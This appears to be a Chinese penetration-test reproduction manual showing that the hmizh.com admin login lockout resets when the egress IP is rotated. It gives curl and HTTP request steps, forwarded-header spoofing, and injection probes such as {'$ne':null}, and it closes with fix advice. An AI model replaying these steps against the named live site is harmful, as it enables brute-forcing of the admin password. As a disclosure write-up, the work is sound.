# hmizh.com /api/admin 管理口令接口——按源 IP 的 8 次/10 分钟锁定可被换出口 IP 无限重置（复现手册）

## 0. 前置条件
- 目标 `https://<TARGET>` 443 可达；**零账号 / 零 Cookie / 零 Token**（接口只认一个 `password` 字段）。
- **至少两个可切换的出口 IP**（第二台云主机，或代理池 rotate）。只有一个出口时无法区分「按 IP 隔离」与「全局限速」，结论不成立。
- **必须直连**：`curl` 一律 `--noproxy '*'`，python 用 `requests(trust_env=False)` / `urllib ProxyHandler({})`。走平台 mitm 代理会把出口统一成同一 IP、并可能改写响应 → 直接得出「换 IP 无效」的假阴性。
- 桌面 Chrome UA；串行，间隔约 1s。遵守授权约束（≤50 次/入口、≤5 分钟）。

## 1. 指纹
```
HTTP/2 401
server: nginx/1.18.0 (Ubuntu)
content-type: application/json
```
- 前端为 Next.js（App Router），后端为 Node.js（畸形 JSON 会回 Node 原文 `JSON.parse` 错误，见第 7 节）。
- 接口契约：`POST /api/admin`，`Content-Type: application/json`，body `{"action":"...","password":"..."}`。

## 2. 基线（一条命令定形态）
```http
POST /api/admin HTTP/2
Host: <TARGET>
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36

{"action":"get_data","password":"admin123"}
```
```http
HTTP/2 401
{"success":false,"message":"管理密码不正确"}
```
判据：固定 401 + 固定中文文案 ⇒ 二值判定（成功只会是 200 + 会话/数据），**没有用户名维度**，无法做账号存在性枚举，也意味着不存在账号级锁定。

```bash
curl -sS -k --noproxy '*' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  -X POST "https://<TARGET>/api/admin" \
  -H 'Content-Type: application/json' \
  -d '{"action":"get_data","password":"admin123"}' \
  -w ' [%{http_code}]\n'
```

## 3. 造 429 基线：8 次/源 IP，窗口 600s
同一出口连续 8 次不同口令（间隔约 1s）：
```
第 1~7 次 → 401 {"success":false,"message":"管理密码不正确"}
第 8 次起 → 429
```
```http
HTTP/2 429
retry-after: 600
server: nginx/1.18.0 (Ubuntu)

{"success":false,"message":"后台验证失败次数过多，请 10 分钟后再试"}
```
判据：阈值 **8 次**、窗口 **600s**，且 401/429 是干净的二值可判定状态。

## 4. 转发头伪造＝阴性对照（不要在这条路上投入）
在被锁定（429）状态下，分别加下列头各打一发：
```
X-Forwarded-For: 45.77.11.22
X-Real-IP: 45.77.11.22
CF-Connecting-IP: 45.77.11.22
True-Client-IP: 45.77.11.22
X-Client-IP: 45.77.11.22
```
结果：**全部仍为 429**，响应文案一致。
结论：限速器取的是**真实 TCP 源 IP**，不采信客户端转发头。这是正确实现 —— 本条漏洞的绕过点**不在这里**。

## 5. 核心绕过：换出口 IP 立即重置
换出口（本例平台代理池 rotate：GW-09 `97.64.69.169` → GW-23 `71.68.213.74`），重放第 2 节**完全相同**的 body：
```http
HTTP/2 401
{"success":false,"message":"管理密码不正确"}
```
判据：换 IP 后立刻从 429 回到 401 ⇒
- 失败计数**完全按源 IP 隔离**；
- 无跨 IP 累计、无 IP 信誉/段级封禁、无全局熔断；
- 「8 次 / 10 分钟」等价于「**每个 IP 8 次 / 10 分钟**」。持 N 个出口即 8N 次/窗口，理论无上限。

## 6. 鉴权面边界（顺带证明问题只在限速设计）
逐项打全，全部返回**同一** 401 + 同一文案、无长度/时延分叉：
```
空口令 / 缺 password / body={}
action = get_dashboard | export_orders | stats | orders | cards | coupons | cdk
password = true | ["admin"] | {"$ne":null} | 0 | null | "' OR '1'='1"
action = ["get_data"]
```
其他路径：
```
/api/admin/issue-cdk        任意方法 / Content-Type / Host 变体 → 固定 503（nginx 608B，请求未进应用层）
/api/admin/{stats,orders,cards,coupons,cdkRedemptions,users,export,dashboard,login,auth,config} → 全部 404
```
即：**不存在免鉴权发码面，也没有类型/注入绕过**；唯一缺口是限速维度。

## 7. 附带轻度 info-expose（Node 原文错误）
```http
POST /api/admin  body: {x
→ HTTP/2 500 {"success":false,"message":"Expected property name or '}' in JSON at position 1"}

POST /api/admin  body: (empty)
→ HTTP/2 500 {"success":false,"message":"Unexpected end of JSON input"}
```
只泄露 `JSON.parse` 错误文本，无堆栈、无路径、无版本号 —— 归类为 low/info，不要当成主漏洞。

## 8. 判据速查
| 现象 | 结论 |
|---|---|
| 401 + 「管理密码不正确」固定文案 | 单字段口令二值判定面，无用户名维度 |
| 第 8 次起 429 + retry-after: 600 | 阈值 8 次 / 窗口 600s |
| 5 种转发头伪造后仍 429 | 计数键 = 真实源 IP（阴性，无绕过） |
| **换出口 IP 后立刻回 401** | **锁定按源 IP 隔离 → 可无限轮换放大（本条成立）** |
| 换出口 IP 后仍 429 | 限速为全局 / IP 段维度 → 本条降级为仅「无验证码、无账号锁定」 |
| 各 action / 类型 / 注入全同一 401 | 无鉴权绕过、无分叉，别再投入 |
| `/api/admin/issue-cdk` 固定 503 | nginx 层拦截，非应用接口 |
| 畸形 JSON 500 + Node 原文错误 | 轻度 info-expose |

## 9. 失败常见原因（排查顺序）
1. **走 mitm 代理** → 出口被统一，看起来「换 IP 无效」。先 `--noproxy '*'` 重来。
2. **只打一两发就断言无限速** → 必须先在同一出口打满 8 次造出 429，再换 IP 看是否回 401。
3. **只换 DNS/SNI 不换出口 IP** → 无效，限速键是 TCP 源 IP。
4. **把 503 当作接口不可用** → 那是 nginx 返回的，请求没进应用层。
5. **只看状态码不看 body / retry-after** → 401 与 429 的 body 文案完全不同，是唯一可靠区分。
6. **把「无验证码」单独当成本条结论** → 无验证码只说明可自动化；必须叠加「换 IP 重置」才构成中危的无限验证面。

## 10. 影响与边界
- **影响**：验证者只要持有多个出口（云主机/代理池），即可把「8 次/10 分钟」放大为不限次数，对 401/200 二值口令接口构成**可无限尝试的在线验证面**。定向 12 组常见口令全阴，未命中后台会话。
- **未取得**：后台会话、`stats / orders / cards / coupons / cdkRedemptions` 数据。
- **未覆盖**：口令正确后的会话形态、后台功能面、是否有后续账号级锁定（接口无用户名维度，理论上不存在）。
- **修复建议方向**（仅供复述）：把限速键从「源 IP」升级为「源 IP + 全局」双层预算，或对单口令后台引入验证码/二次因子/失败次数全局限额。